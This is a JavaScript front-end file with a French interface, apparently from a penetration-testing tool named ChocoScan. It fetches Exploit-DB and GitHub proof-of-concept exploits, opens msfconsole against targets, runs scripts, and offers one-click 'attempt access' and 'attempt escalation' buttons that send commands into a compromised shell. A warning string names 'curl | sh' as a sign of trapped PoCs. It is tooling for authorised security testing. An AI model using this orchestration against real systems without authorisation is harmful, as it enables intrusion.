  if (!adv.msf.length && !others.length) {
    blocks.push(h("p", { class: "muted" }, "Aucun exploit candidat repéré pour cette faille. Vérifie-la (bouton Vérification), ou cherche à la main sur la page du NVD."));
  }
  blocks.push(h("div", { class: "row left" },
    h("button", { class: "ghost small", onclick: () => placardDialog(f) }, "🗄️ Chercher un PoC sur GitHub")));
  blocks.push(h("p", { class: "muted small" }, "ChocoScan n'exécute rien tout seul : ouvrir msfconsole ou lancer un script récupéré reste un clic de plus, et « run » (ou l'exécution) est toujours le tien."));
  $("#xpl-body").replaceChildren(...blocks);
}

// Ouvre msfconsole déjà pointé sur le module (RHOSTS/LHOST posés) : le même geste
// qu'un « ⬇ EDB-xxx » suivi de « ▶ Lancer », pour que tout exploit trouvé se traite pareil.
async function launchMsf(module, adv, btn) {
  btn.disabled = true; btn.textContent = "Ouverture…";
  try {
    const job = await api(`/api/workspaces/${S.ws}/access/msf/launch`, {
      method: "POST", body: { module, rhost: adv.host, rport: adv.port } });
    toast("msfconsole ouvert — tape « run » quand tu es prêt");
    $("#dlg-exploit").close();
    await refreshJobs();
    await selectJob(job.id);
  } catch (e) { toast(e.message, true); }
  finally { btn.disabled = false; btn.textContent = "▶ Ouvrir msfconsole"; }
}

async function fetchExploit(id) {
  try {
    const info = await api(`/api/workspaces/${S.ws}/exploits`, { method: "POST", body: { edb: id } });
    toast(info.kept ? `EDB-${id} est déjà dans le workspace : ta version est gardée` : `EDB-${id} copié dans le workspace`);
    await showExploit(info);
    if (S.phase === "exploits") render();
  } catch (e) {
    toast(e.message, true);
  }
}

async function showExploit(info) {
  const dlg = $("#dlg-exploit");
  $("#xpl-title").textContent = info.source ? `PoC GitHub : ${info.name}` : info.edb ? `Exploit EDB-${info.edb} : ${info.name}` : `Script : ${info.name}`;
  let code = "";
  try { code = await api(`/api/workspaces/${S.ws}/exploits/${encodeURIComponent(info.name)}`); }
  catch (e) { code = e.message; }
  const adaptBox = h("div", {});
  const runInterp = h("select", {}, [["auto", "Auto"], ["python3", "python3"], ["bash", "bash"], ["sh", "sh"], ["ruby", "ruby"], ["perl", "perl"]]
    .map(([v, l]) => h("option", { value: v }, l)));
  const runArgs = h("input", { class: "mono grow", placeholder: "Arguments", value: S.state.target || "" });
  const runBtn = h("button", { class: "small", title: "Lance ce fichier comme un job (routé par le pivot si actif), sans shell" }, "▶ Lancer");
  runBtn.onclick = () => runExploitFile(info.name, runArgs, runInterp, runBtn);
  $("#xpl-body").replaceChildren(
    h("p", { class: "small" }, "Copié dans ", h("code", {}, info.shown || info.path),
      ". ChocoScan ne lance rien tout seul : lis le code, adapte-le (bouton ci-dessous) puis clique sur « Lancer » quand tu es prêt — ou exécute-le toi-même ailleurs."),
    h("div", { class: "row left" },
      h("button", { class: "small", onclick: () => download(`/api/workspaces/${S.ws}/exploits/${encodeURIComponent(info.name)}`, info.name) }, "Télécharger"),
      h("button", { class: "ghost small", onclick: () => copy(info.path) }, "Copier le chemin"),
      h("button", { class: "ghost small", title: "Repérer les valeurs à régler (RHOST, LPORT, URL…) avec les valeurs suggérées depuis le workspace",
        onclick: () => adaptExploit(info.name, adaptBox) }, "🎯 Adapter à la cible"),
      info.url ? h("a", { href: info.url, target: "_blank", rel: "noreferrer", class: "small" }, info.source ? `${info.source} ↗` : "Page Exploit-DB") : null),
    info.source ? h("p", { class: "hint small" }, POC_WARNING) : null,
    adaptBox,
    h("div", { class: "row left" }, h("span", { class: "muted small" }, "Lancer :"), runInterp, runArgs, runBtn),
    h("pre", { class: "xpl-code" }, code));
  if (!dlg.open) dlg.showModal();
}

// Lance un exploit déjà copié dans exploits/ — même endpoint que l'Atelier Scripts, pour que
// « récupéré » mène toujours au même dernier geste, quelle que soit son origine (EDB, msf, script).
async function runExploitFile(fname, argsIn, interp, btn) {
  btn.disabled = true; btn.textContent = "Lancement…";
  try {
    const job = await api(`/api/workspaces/${S.ws}/exploits/${encodeURIComponent(fname)}/run`, {
      method: "POST", body: { args: argsIn.value, interpreter: interp.value } });
    toast(`Exploit lancé : ${fname}`);
    $("#dlg-exploit").close();
    await refreshJobs();
    await selectJob(job.id);
  } catch (e) { toast(e.message, true); }
  finally { btn.disabled = false; btn.textContent = "▶ Lancer"; }
}

// Repère, dans un exploit copié, ce qu'il faut adapter à la cible.
async function adaptExploit(fname, box) {
  box.replaceChildren(h("p", { class: "muted small" }, "Analyse…"));
  let res;
  try { res = await api(`/api/workspaces/${S.ws}/exploits/${encodeURIComponent(fname)}/adapt`); }
  catch (e) { box.replaceChildren(h("p", { class: "danger-text small" }, e.message)); return; }
  const out = [h("h4", {}, "À adapter")];
  res.notes.forEach((n) => out.push(h("p", { class: "muted small" }, n)));
  if (res.usage) out.push(h("p", { class: "small" }, "Mode d'emploi repéré : ", h("code", {}, res.usage)));
  if (res.fields.length) {
    out.push(h("table", { class: "adapt-table" },
      h("tr", {}, h("th", {}, "Ligne"), h("th", {}, "Variable"), h("th", {}, "Actuel"), h("th", {}, "Suggéré"), h("th", {}, "")),
      ...res.fields.map((f) => h("tr", { class: f.placeholder ? "adapt-ph" : "" },
        h("td", {}, "L" + f.line),
        h("td", {}, h("code", {}, f.name), h("span", { class: "muted small" }, " " + f.role)),
        h("td", {}, h("code", {}, f.current || "—")),
        h("td", {}, f.suggested ? h("code", {}, f.suggested) : h("span", { class: "muted" }, "—")),
        h("td", {}, f.suggested ? h("button", { class: "ghost small", onclick: () => copy(f.suggested) }, "Copier") : null)))));
  }
  box.replaceChildren(...out);
}

// Les failles à tenter en premier (confirmées, puis exploit public, KEV, CVSS).
// Tente l'accès initial en un clic : meilleur exploit candidat de la faille, récupéré et
// lancé directement (msfconsole ouvert ou exploit EDB lancé comme un script). Partagé par
// le plan « Par où commencer » et la fiche d'une faille (accessDialog).
async function attemptAccess(ref, btn) {
  const was = btn.textContent;
  btn.disabled = true; btn.textContent = "Tentative…";
  try {
    const job = await api(`/api/workspaces/${S.ws}/access/attempt`, { method: "POST", body: ref });
    toast(job.kind === "metasploit" ? `msfconsole ouvert sur ${job.module} — tape « run » quand tu es prêt`
      : `Exploit EDB-${job.edb} récupéré et lancé : ${job.file}`);
    $("#dlg-exploit").close();
    await refreshJobs();
    await selectJob(job.id);
  } catch (e) { toast(e.message, true); }
  finally { btn.disabled = false; btn.textContent = was; }
}

function accessPlanPanel() {
  const box = h("div", { class: "panel" });
  api(`/api/workspaces/${S.ws}/access/plan`).then(({ targets }) => {
    if (!targets.length) return box.remove();
    box.replaceChildren(h("h3", {}, "🎯 Par où commencer"),
      h("ul", { class: "xpl-list" }, targets.slice(0, 5).map((t) => {
        const tryBtn = h("button", { class: "small",
          title: "Prend le meilleur exploit candidat et le lance direct (msfconsole ou script EDB)" }, "▶ Tenter l'accès");
        tryBtn.onclick = () => attemptAccess({ cve: t.cve, host: t.host, port: t.port }, tryBtn);
        return h("li", {}, tryBtn,
          h("button", { class: "ghost small", onclick: () => accessDialog(t) }, "Adapter l'exploit"),
          h("code", {}, t.cve), h("span", { class: "muted small" }, ` ${t.target} · ${t.confidence}${t.kev ? " · KEV" : ""}`));
      })));
  }).catch(() => box.remove());
  return box;
}

// ── Placard à CVE : PoC GitHub gardés pour toutes les cibles ──────────────────
const POC_WARNING = "⚠ Personne n'a relu ce code avant toi, et de faux PoC piégés visent les pentesters : lis-le en entier (base64, exec, curl | sh, dépendances inconnues…) avant de le lancer, de préférence dans une VM.";

function placardDialog(f) {
  $("#xpl-title").textContent = `PoC GitHub — ${f.cve}`;
  $("#xpl-body").replaceChildren(placardBox(f.cve));
  if (!$("#dlg-exploit").open) $("#dlg-exploit").showModal();
}

function placardPanel() {
  return h("div", { class: "panel", id: "placard" }, h("h3", {}, "🗄️ Placard à CVE"),
    h("p", { class: "muted small" }, "Exploit-DB n'a pas tout : cherche un PoC sur GitHub, ou colle le lien de celui que tu as trouvé. Il est téléchargé et rangé ici, pour toutes tes cibles. Rien n'est exécuté."),
    placardBox(""));
}

/** Recherche GitHub, ajout par lien et contenu du placard ; `cve` limite le tout à une CVE. */
function placardBox(cve) {
  const results = h("div", {}), list = h("div", {});
  const busy = async (btn, label, fn) => {
    const was = btn.textContent;
    btn.disabled = true; btn.textContent = label;
    try { return await fn(); } catch (e) { toast(e.message, true); return null; }
    finally { btn.disabled = false; btn.textContent = was; }
  };
  const store = async (btn, body) => {
    const e = await busy(btn, "Téléchargement…", () => api("/api/placard", { method: "POST", body }));
    if (!e) return false;
    toast(e.updated ? `${e.name} mis à jour dans le placard` : `${e.name} rangé dans le placard`);
    if (cve && !e.cves.includes(cve)) toast(`${e.name} est rangé, mais pas pour ${cve}`, true);
    await changed();
    return true;
  };

  // Recherche
  const q = h("input", { class: "grow", value: cve, placeholder: "CVE-2021-41773 ou « vsftpd 2.3.4 »", "aria-label": "Recherche GitHub", spellcheck: "false" });
  const go = h("button", { class: "small" }, "🔎 Chercher sur GitHub");
  const result = (r, id) => {
    const btn = h("button", { class: "small", disabled: r.saved }, r.saved ? "✓ Rangé" : "+ Ranger");
    btn.onclick = async () => {
      if (await store(btn, { url: r.url, cve: id })) { btn.disabled = true; btn.textContent = "✓ Rangé"; }
    };
    return h("li", {}, btn, h("a", { href: r.url, target: "_blank", rel: "noreferrer" }, r.name),
      h("span", { class: "muted small" }, `★ ${r.stars}${r.updated ? ` · ${r.updated}` : ""}${r.fork ? " · fork" : ""}${r.description ? ` · ${r.description}` : ""}`));
  };
  go.onclick = async () => {
    const res = await busy(go, "Recherche…", () => api(`/api/placard/search?q=${encodeURIComponent(q.value)}`));
    if (!res) return;
    const rows = res.results.map((r) => result(r, res.cve || cve));
    const more = rows.splice(8);
    results.replaceChildren(
      h("p", { class: "muted small" }, res.total ? `${res.total} dépôt(s) trouvé(s) pour « ${res.query} », les plus pertinents d'abord. Ouvre le lien pour juger avant de ranger.` : `Aucun dépôt trouvé pour « ${res.query} ».`),
      ...res.errors.map((e) => h("p", { class: "hint small" }, `Résultats partiels : ${e}`)),
      h("ul", { class: "xpl-list placard-results" }, rows),
      ...(more.length ? [h("details", {}, h("summary", {}, `${more.length} autre(s)`), h("ul", { class: "xpl-list placard-results" }, more))] : []));
  };
  q.onkeydown = (e) => { if (e.key === "Enter") { e.preventDefault(); go.click(); } };

  // Ajout à la main
  const url = h("input", { class: "grow", type: "url", placeholder: "https://github.com/auteur/depot (ou un dossier, un fichier, un gist)", "aria-label": "Lien GitHub", spellcheck: "false" });
  const cveIn = h("input", { value: cve, placeholder: "CVE (facultatif)", "aria-label": "CVE du PoC", spellcheck: "false" });
  const note = h("input", { class: "grow", placeholder: "Note : python2, marche sur telle box…", "aria-label": "Note", maxlength: 2000 });
  const addBtn = h("button", { class: "small" }, "+ Ranger ce lien");
  addBtn.onclick = async () => {
    if (!url.value.trim()) return toast("Colle un lien GitHub", true);
    if (await store(addBtn, { url: url.value, cve: cveIn.value, note: note.value })) { url.value = ""; note.value = ""; cveIn.value = cve; }
  };

  // Contenu du placard
  const filter = h("input", { placeholder: "Filtrer : CVE, nom, note…", "aria-label": "Filtrer le placard", spellcheck: "false" });
  let all = [];
  const file = (e, f) => h("li", {},
    h("button", { class: "ghost small", onclick: () => placardFile(e, f.path) }, "Lire"),
    h("button", { class: "small", title: "Copie ce fichier dans exploits/ de la cible, sans droit d'exécution, pour l'adapter et le lancer",
      onclick: () => placardCopy(e, f.path) }, "⬇ Copier dans la cible"),
    h("code", {}, f.path), h("span", { class: "muted small" }, `${(f.size / 1024).toFixed(1)} Ko`));
  const entry = (e) => h("details", { class: "placard-entry" },
    h("summary", {}, h("strong", {}, e.cves.length ? e.cves.slice(0, 3).join(", ") + (e.cves.length > 3 ? "…" : "") : "Sans CVE"), ` ${e.name} `,
      h("span", { class: "muted small" }, `${e.files.length} fichier(s)${e.stars != null ? ` · ★ ${e.stars}` : ""}${e.note ? ` · ${e.note}` : ""}`)),
    e.description ? h("p", { class: "small" }, e.description) : null,
    h("div", { class: "row left wrap" },
      h("a", { href: e.url, target: "_blank", rel: "noreferrer", class: "small" }, "Voir sur GitHub ↗"),
      h("span", { class: "muted small" }, `rangé ${jWhen(e.added)}${e.commit ? ` · commit ${e.commit.slice(0, 7)}` : ""}${e.skipped ? ` · ${e.skipped} fichier(s) ignoré(s), trop gros ou non pris en charge` : ""}`),
      h("button", { class: "ghost small", title: "Télécharger la dernière version (les copies dans tes cibles ne changent pas)",
        onclick: (ev) => store(ev.target, { url: e.url }) }, "Mettre à jour"),
      h("button", { class: "ghost small danger-text", onclick: async () => {
        if (!confirm(`Retirer ${e.name} du placard ?`)) return;
        try { await api(`/api/placard/${e.id}`, { method: "DELETE" }); await changed(); } catch (x) { toast(x.message, true); }
      } }, "Retirer")),
    h("ul", { class: "xpl-list" }, e.files.slice(0, 40).map((f) => file(e, f))),
    e.files.length > 40 ? h("p", { class: "muted small" }, `… et ${e.files.length - 40} autres fichiers (voir le dépôt).`) : null);
  const draw = () => {
    const words = filter.value.toLowerCase().split(/\s+/).filter(Boolean);
    const shown = all.filter((e) => { const t = [e.name, e.note, e.description, ...e.cves].join(" ").toLowerCase(); return words.every((w) => t.includes(w)); });
    list.replaceChildren(
      h("h4", {}, cve ? `Dans ton placard pour ${cve} (${all.length})` : `Dans ton placard (${all.length})`),
      all.length > 5 ? filter : "",
      ...(shown.length ? shown.map(entry) : [h("p", { class: "muted small" }, all.length ? "Rien ne correspond au filtre." : "Vide pour l'instant.")]));
  };
  filter.oninput = () => { draw(); filter.focus(); };
  const load = async () => {
    try { all = await api(`/api/placard${cve ? `?cve=${encodeURIComponent(cve)}` : ""}`); draw(); } catch (e) { toast(e.message, true); }
  };
  // Depuis la fenêtre d'une CVE, le panneau de l'onglet (derrière) doit suivre
  const changed = async () => { await load(); if (cve && $("#placard")) $("#placard").replaceWith(placardPanel()); };
  load();
  return h("div", { class: "placard" },
    h("div", { class: "row left wrap" }, q, go), results,
    h("div", { class: "row left wrap" }, url, cveIn), h("div", { class: "row left wrap" }, note, addBtn),
    list);
}

async function placardFile(e, path) {
  let code;
  try { code = await api(`/api/placard/${e.id}/file?path=${encodeURIComponent(path)}`); }
  catch (x) { return toast(x.message, true); }
  if (typeof code !== "string") code = JSON.stringify(code, null, 2);
  $("#xpl-title").textContent = `${e.name} : ${path}`;
  $("#xpl-body").replaceChildren(
    h("p", { class: "hint small" }, POC_WARNING),
    h("div", { class: "row left" },
      h("button", { class: "small", onclick: () => placardCopy(e, path) }, "⬇ Copier dans la cible"),
      h("a", { href: e.url, target: "_blank", rel: "noreferrer", class: "small" }, "Voir sur GitHub ↗")),
    h("pre", { class: "xpl-code" }, code));
  if (!$("#dlg-exploit").open) $("#dlg-exploit").showModal();
}

async function placardCopy(e, path) {
  try {
    const info = await api(`/api/workspaces/${S.ws}/placard`, { method: "POST", body: { id: e.id, path } });
    toast(info.kept ? `${info.name} est déjà dans la cible : ta version est gardée` : `${info.name} copié dans la cible`);
    await showExploit(info);
    if (S.phase === "exploits") render();
  } catch (x) { toast(x.message, true); }
}

function exploitsPanel() {
  const box = h("div", { class: "panel" });
  api(`/api/workspaces/${S.ws}/exploits`).then((files) => {
    if (!files.length) return box.remove();
    box.replaceChildren(h("h3", {}, `Exploits copiés (${files.length})`),
      h("ul", { class: "xpl-list" }, files.map((x) => h("li", {},
        h("button", { class: "ghost small", onclick: () => showExploit(x) }, "Voir"),
        h("code", {}, x.name), h("span", { class: "muted small" }, ` ${(x.size / 1024).toFixed(1)} Ko`),
        x.url ? h("a", { href: x.url, target: "_blank", rel: "noreferrer", class: "small" }, x.source ? ` ${x.source}` : ` EDB-${x.edb}`) : null))));
  }).catch(() => box.remove());
  return box;
}

// ── Atelier Scripts / PoC (workspace/exploits/) ───────────────────────────────
function scriptsBlock() {
  const box = h("div", { class: "panel" });
  const nameIn = h("input", { class: "mono", placeholder: "poc.py", value: "poc.py", spellcheck: "false" });
  const interp = h("select", {}, [["auto", "Auto"], ["python3", "python3"], ["bash", "bash"], ["sh", "sh"]].map(([v, l]) => h("option", { value: v }, l)));
  const argsIn = h("input", { class: "mono grow", placeholder: "Arguments ({target}, {domain}, {url}, {lhost}, {lport})", spellcheck: "false" });
  const editor = h("textarea", { class: "script-editor", rows: 12, spellcheck: "false", placeholder: "#!/usr/bin/env python3\nimport sys\nprint('Cible :', sys.argv[1:])\n" });
  const listEl = h("div", { class: "row left" });
  const statusEl = h("span", { class: "muted small" });

  const loadList = async () => {
    try {
      const files = await api(`/api/workspaces/${S.ws}/exploits`);
      listEl.replaceChildren(
        files.length ? h("span", { class: "muted small" }, "Fichiers :") : h("span", { class: "muted small" }, "Aucun script enregistré dans exploits/."),
        ...files.map((f) => h("button", { type: "button", class: "ghost small", onclick: () => openFile(f.name) }, f.name)));
    } catch { listEl.replaceChildren(); }
  };

  const openFile = async (fname) => {
    try {
      const txt = await api(`/api/workspaces/${S.ws}/exploits/${encodeURIComponent(fname)}`);
      nameIn.value = fname;
      editor.value = txt;
      statusEl.textContent = `Chargé : ${fname}`;
    } catch (e) { toast(e.message, true); }
  };

  const saveFile = async () => {
    const fname = nameIn.value.trim();
    if (!fname) return toast("Indique un nom de fichier (ex : poc.py)", true);
    try {
      const r = await api(`/api/workspaces/${S.ws}/exploits/${encodeURIComponent(fname)}`, { method: "PUT", body: { content: editor.value } });
      nameIn.value = r.name;
      statusEl.textContent = `Enregistré (${r.size} octets)`;
      toast(`Script ${r.name} enregistré`);
      await loadList();
      return r.name;
    } catch (e) { toast(e.message, true); return null; }
  };

  const runFile = async () => {
    const saved = await saveFile();
    if (!saved) return;
    try {
      const job = await api(`/api/workspaces/${S.ws}/exploits/${encodeURIComponent(saved)}/run`, {
        method: "POST",
        body: { args: argsIn.value, interpreter: interp.value },
      });
      toast(`Script lancé : ${saved}`);
      await refreshJobs();
      await selectJob(job.id);
    } catch (e) { toast(e.message, true); }
  };

  const delFile = async () => {
    const fname = nameIn.value.trim();
    if (!fname || !confirm(`Supprimer le script « ${fname} » ?`)) return;
    try {
      await api(`/api/workspaces/${S.ws}/exploits/${encodeURIComponent(fname)}`, { method: "DELETE" });
      editor.value = "";
      statusEl.textContent = `Supprimé : ${fname}`;
      toast(`Script ${fname} supprimé`);
      await loadList();
    } catch (e) { toast(e.message, true); }
  };

  box.append(
    h("h3", {}, "🧪 Atelier Scripts / PoC"),
    h("p", { class: "muted small" }, "Écris, modifie et exécute tes scripts Python/Bash/Sh directement dans le workspace (routés automatiquement par le pivot si actif). Variables utilisables dans les arguments : ",
      h("code", {}, "{target}"), " ", h("code", {}, "{domain}"), " ", h("code", {}, "{url}"), " ", h("code", {}, "{lhost}"), " ", h("code", {}, "{lport}"), " ", h("code", {}, "{ws_dir}")),
    listEl,
    h("div", { class: "row left" },
      h("label", {}, "Fichier", nameIn),
      h("label", {}, "Interpréteur", interp),
      h("label", { class: "grow" }, "Arguments", argsIn)),
    editor,
    h("div", { class: "row left" },
      h("button", { type: "button", class: "small", onclick: runFile }, "▶ Enregistrer & Exécuter"),
      h("button", { type: "button", class: "ghost small", onclick: saveFile }, "💾 Enregistrer"),
      h("button", { type: "button", class: "ghost small danger-text", onclick: delFile }, "Supprimer"),
      statusEl));
  loadList();
  return box;
}

// ── Triage PrivEsc (Linux & Windows) ──────────────────────────────────────────
const QUEST = { render: null, all: false };

// Sonde lecture seule dans le shell actif, puis mémorisée pour alimenter les quêtes.
async function probeActiveShell(os) {
  const s = activeShell();
  if (!s) throw new Error("Aucun shell actif : ouvre un listener, SSH ou WinRM");
  const probe = await api(`/api/postexploit/privesc-probe?os=${os}`);
  const res = await api(`/api/workspaces/${S.ws}/shells/${s.id}/exec`, { method: "POST", body: { cmd: probe.cmd, timeout: 30 } });
  const out = res.stdout || "";
  if (out.trim()) {
    try { await api(`/api/workspaces/${S.ws}/quests/probe`, { method: "POST", body: { text: out, os } }); if (QUEST.render) QUEST.render(); }
    catch (e) { toast(e.message, true); }
  }
  return out;
}

const QUEST_CAT = { enum: "🔎", foothold: "🚪", stabilize: "⌨️", user: "🚩", privesc: "🪜", root: "👑", loot: "💰", pivot: "🌐", creds: "🔑", exploit: "💥", ad: "🏰" };

// Pistes montrées d'office ; les autres sont derrière « Voir tout »
const QUEST_TOP = 5;
// Hors tableau de bord, un onglet ne montre que les pistes qui le concernent
const QUEST_TAB = {
  enum: ["enum"], ad: ["ad"],
  post: ["foothold", "stabilize", "user", "privesc", "root", "loot", "pivot", "creds"],
};

/** Regroupe ce qui se joue au même endroit : les CVE d'un même service, et les PoC de searchsploit. */
function questGroups(side) {
  const groups = new Map();
  for (const q of side) {
    const same = q.cat !== "exploit" ? q.id : q.cve ? `cve ${q.host}:${q.port}` : "poc";
    const key = `${q.status} ${same}`;
    if (!groups.has(key)) groups.set(key, []);
    groups.get(key).push(q);
  }
  return [...groups.values()];
}

// Journal de quêtes : chaque piste devient une mission à valider, façon RPG.
function questsBlock() {
  const box = h("div", { class: "panel quests" });
  const body = h("div", {});

  const sendCmd = (cmd) => {
    const line = cmd.split("  #")[0].trim();
    if (!line) return;
    if (sendToShell(line + "\n")) toast(`Envoyé au shell : ${line.slice(0, 50)}`);
  };

  const testCred = async (q, btn) => {
    btn.disabled = true; btn.textContent = "Test…";
    try {
      const r = await api(`/api/workspaces/${S.ws}/quests/creds/${encodeURIComponent(q.cred_id)}/test`, { method: "POST", body: {} });
      toast(r.ok && r.ok.length ? `Marche sur : ${r.ok.join(", ")}` : "Aucun compte ne fonctionne", !r.ok.length);
      QUEST.render();
    } catch (e) { toast(e.message, true); }
    finally { btn.disabled = false; btn.textContent = "🔑 Tester"; }
  };

  const tunnelCred = async (q, btn) => {
    const cred = S.state.creds.find((c) => c.valid !== false && c.kind === "mot de passe" && c.user);
    if (!cred) { toast("Aucun mot de passe valide pour monter un tunnel", true); return; }
    btn.disabled = true; btn.textContent = "Tunnel…";
    try {
      const r = await api(`/api/workspaces/${S.ws}/quests/tunnel`, { method: "POST", body: { cred_id: cred.id, port: q.port || 0 } });
      toast(`Tunnel actif sur 127.0.0.1:${r.port}, routé`);
    } catch (e) { toast(e.message, true); }
    finally { btn.disabled = false; btn.textContent = "🔌 Tunnel direct"; }
  };

  const runPoc = async (path, argsInput, btn) => {
    btn.disabled = true; btn.textContent = "Lancement…";
    try {
      await api(`/api/workspaces/${S.ws}/quests/exploit`, { method: "POST", body: { path, args: argsInput.value } });
      toast("PoC lancé — regarde la console du job");
    } catch (e) { toast(e.message, true); }
    finally { btn.disabled = false; btn.textContent = "▶ Lancer"; }
  };

  const fetchPoc = async (q, btn, box) => {
    btn.disabled = true; btn.textContent = "Récupération…";
    try {
      const r = await api(`/api/workspaces/${S.ws}/quests/poc`, { method: "POST", body: { edb_id: q.edb_id } });
      const args = h("input", { class: "mono grow", value: S.state.target || "", placeholder: "arguments du PoC" });
      let launch = h("span", { class: "muted small" }, "À compiler ou éditer à la main");
      if (r.interpreter) { launch = h("button", { class: "small" }, "▶ Lancer"); launch.onclick = () => runPoc(r.path, args, launch); }
      box.replaceChildren(
        h("div", { class: "muted small" }, `${r.name}${r.interpreter ? " · " + r.interpreter : ""} — lis le code avant de lancer`),
        h("pre", { class: "mono poc-code" }, r.content),
        h("div", { class: "row left" }, h("span", { class: "muted small" }, "Args :"), args, launch));
    } catch (e) { toast(e.message, true); box.replaceChildren(); }
    finally { btn.disabled = false; btn.textContent = "⬇ Récupérer le PoC"; }
  };

  // Quêtes d'énumération : ouvrir l'outil, le Repeater ou l'onglet. Rien ne part sans ton clic.
  const enumActions = (q) => {
    if (q.cat !== "enum" && q.cat !== "ad") return null;
    const tool = q.tool && S.reg.tools.find((t) => t.id === q.tool);
    return h("div", { class: "row left" },
      tool ? h("button", { class: "small", onclick: () => runDialog(tool, q.values) }, `▶ ${tool.name}`) : null,
      q.request ? h("button", { class: "small", onclick: () => repeaterDialog({ ...q.request }) }, "🔁 Repeater") : null,
      q.goto ? h("button", { class: "small", onclick: () => goTab(q.goto) }, "Ouvrir l'onglet") : null);
  };

  const questItem = (q) => {
    const done = q.status === "done";
    const pocBox = h("div", { class: "poc-box" });
    const extras = [];
    if (q.cat === "creds" && q.cred_id) {
      const b = h("button", { class: "small", title: "Teste ce mot de passe sur les comptes de la machine (su, shell actif)" }, "🔑 Tester");
      b.onclick = () => testCred(q, b); extras.push(b);
    }
    if (q.cat === "pivot" && q.port) {
      const b = h("button", { class: "small", title: "Monte un tunnel SSH avec un mot de passe valide et route dessus" }, "🔌 Tunnel direct");
      b.onclick = () => tunnelCred(q, b); extras.push(b);
    }
    if (q.cat === "exploit" && q.edb_id) {
      const b = h("button", { class: "small", title: "Télécharge le PoC depuis Exploit-DB, à lire puis lancer" }, "⬇ Récupérer le PoC");
      b.onclick = () => fetchPoc(q, b, pocBox); extras.push(b);
    }
    const row = h("div", { class: `quest sev-${q.severity}${done ? " done" : ""}${q.current ? " current" : ""}` },
      h("div", { class: "row left" },
        h("span", { class: "quest-icon" }, done ? "✓" : (QUEST_CAT[q.cat] || "•")),
        h("strong", { class: "grow" }, q.title),
        q.ref ? h("a", { href: q.ref, target: "_blank", rel: "noreferrer", class: "small" }, q.cat === "exploit" ? "Exploit-DB ↗" : "GTFOBins ↗") : null,
        !q.auto ? h("label", { class: "chk small", title: "Marquer cette quête comme faite" },
          h("input", { type: "checkbox", checked: done, onchange: (e) => toggleQuest(q, e.target.checked) }), "fait") : null,
        !q.auto ? h("button", { class: "ghost small", title: "Masquer cette quête", onclick: () => hideQuest(q) }, "✕") : null),
      q.why ? h("p", { class: "muted small" }, q.why) : null,
      q.command ? h("div", { class: "row left quest-cmd" },
        h("code", { class: "grow mono" }, q.command),
        // Les commandes AD partent de ta machine, pas du shell de la cible
        q.cat === "ad" || q.local ? null : h("button", { class: "small", onclick: () => sendCmd(q.command), title: "Envoyer au shell actif (tu valides en cliquant)" }, "▶ Shell"),
        h("button", { class: "ghost small", onclick: () => copyText(q.command, "Commande copiée") }, "Copier"),
        ...extras) : (extras.length ? h("div", { class: "row left" }, ...extras) : null),
      enumActions(q),
      pocBox);
    return row;
  };

  // L'étape en cours est détaillée ; les autres tiennent sur une ligne, à déplier au besoin
  const mainItem = (q) => {
    if (q.current) return questItem(q);
    const done = q.status === "done";
    return fold(`${S.ws} ${q.id}`, [h("span", { class: "quest-icon" }, done ? "✓" : (QUEST_CAT[q.cat] || "•")), h("strong", {}, q.title)],
      () => questItem(q).querySelectorAll(":scope > p, :scope > .quest-cmd"), { session: true, cls: `quest mini${done ? " done" : ""}` });
  };

  const questGroup = (list) => {
    const [first, ...rest] = list;
    const item = questItem(first);
    if (rest.length) item.append(fold(`${S.ws} ${first.id}`,
      first.cve ? `+ ${rest.length} autre(s) CVE sur ${first.host}:${first.port}` : `+ ${rest.length} autre(s) PoC`,
      // La même recherche searchsploit vaut pour tout le service : inutile de la répéter
      () => rest.map((q) => questItem(q.command === first.command ? { ...q, command: "" } : q)), { session: true }));
    return item;
  };

  const toggleQuest = async (q, done) => {
    try { draw(await api(`/api/workspaces/${S.ws}/quests/${encodeURIComponent(q.id)}`, { method: "POST", body: { done } })); }
    catch (e) { toast(e.message, true); }
  };
  const hideQuest = async (q) => {
    try { draw(await api(`/api/workspaces/${S.ws}/quests/${encodeURIComponent(q.id)}`, { method: "DELETE" })); }
    catch (e) { toast(e.message, true); }
  };

  const draw = (d) => {
    const main = d.quests.filter((q) => q.line === "main");
    const side = d.quests.filter((q) => q.line === "side");
    const pct = d.main_total ? Math.round((d.main_done / d.main_total) * 100) : 0;
    const probeBtn = h("button", { class: "small", onclick: async () => {
      probeBtn.disabled = true; probeBtn.textContent = "Sondage…";
      try { await probeActiveShell(d.os); if (!activeShell()) toast("Aucun shell actif", true); }
      catch (e) { toast(e.message, true); }
      finally { probeBtn.textContent = "🔍 Sonder le shell actif"; probeBtn.disabled = false; }
    } }, "🔍 Sonder le shell actif");
    // Envoie direct la meilleure piste d'élévation repérée — même geste que son bouton « ▶ Shell »,
    // mais toujours le même bouton, quelle que soit la piste trouvée (GTFOBins, sudo, cron…).
    const attemptBtn = h("button", { class: "small",
      title: "Envoie direct la meilleure piste d'élévation repérée dans le shell actif" }, "▶ Tenter l'élévation");
    attemptBtn.onclick = () => {
      if (!activeShell()) { toast("Aucun shell actif : ouvre d'abord un shell", true); return; }
      const next = side.find((q) => q.status !== "done" && q.command && q.cat !== "ad" && !q.local
        && (q.cat === "privesc" || q.cat === "root"));
      if (!next) { toast("Aucune piste d'élévation prête : sonde le shell actif", true); return; }
      sendCmd(next.command);
    };
    const cats = QUEST_TAB[S.phase];
    const here = cats ? side.filter((q) => cats.includes(q.cat)) : side;
    const todo = (list) => list.filter((q) => q.status !== "done").length;
    const elsewhere = todo(side) - todo(here);
    const groups = questGroups(here);
    const shown = QUEST.all || groups.length <= QUEST_TOP ? groups : groups.slice(0, QUEST_TOP);
    const more = groups.length > QUEST_TOP ? h("button", { class: "ghost small", onclick: () => { QUEST.all = !QUEST.all; draw(d); } },
      QUEST.all ? "Réduire" : `Voir tout (${here.length} pistes)`) : null;
    const leads = [
      here.length ? h("h4", {}, `Pistes (${todo(here)})`) : null,
      ...shown.map(questGroup), more,
      elsewhere ? h("p", { class: "muted small" }, `${elsewhere} autre(s) piste(s) hors de cet onglet. `,
        h("a", { href: "#", onclick: (e) => { e.preventDefault(); goTab("dashboard"); } }, "Voir dans le Tableau de bord")) : null].filter(Boolean);
    const mainLine = main.map(mainItem);
    body.replaceChildren(
      h("div", { class: "quest-head" },
        h("div", { class: "grow" }, h("strong", {}, `Objectif : ${d.current}`),
          h("div", { class: "quest-bar" }, h("span", { style: `width:${pct}%` }))),
        h("span", { class: "muted small" }, `${d.main_done}/${d.main_total}`)),
      // Avant le shell, les pistes d'énumération sont ce qu'il y a à faire : en premier
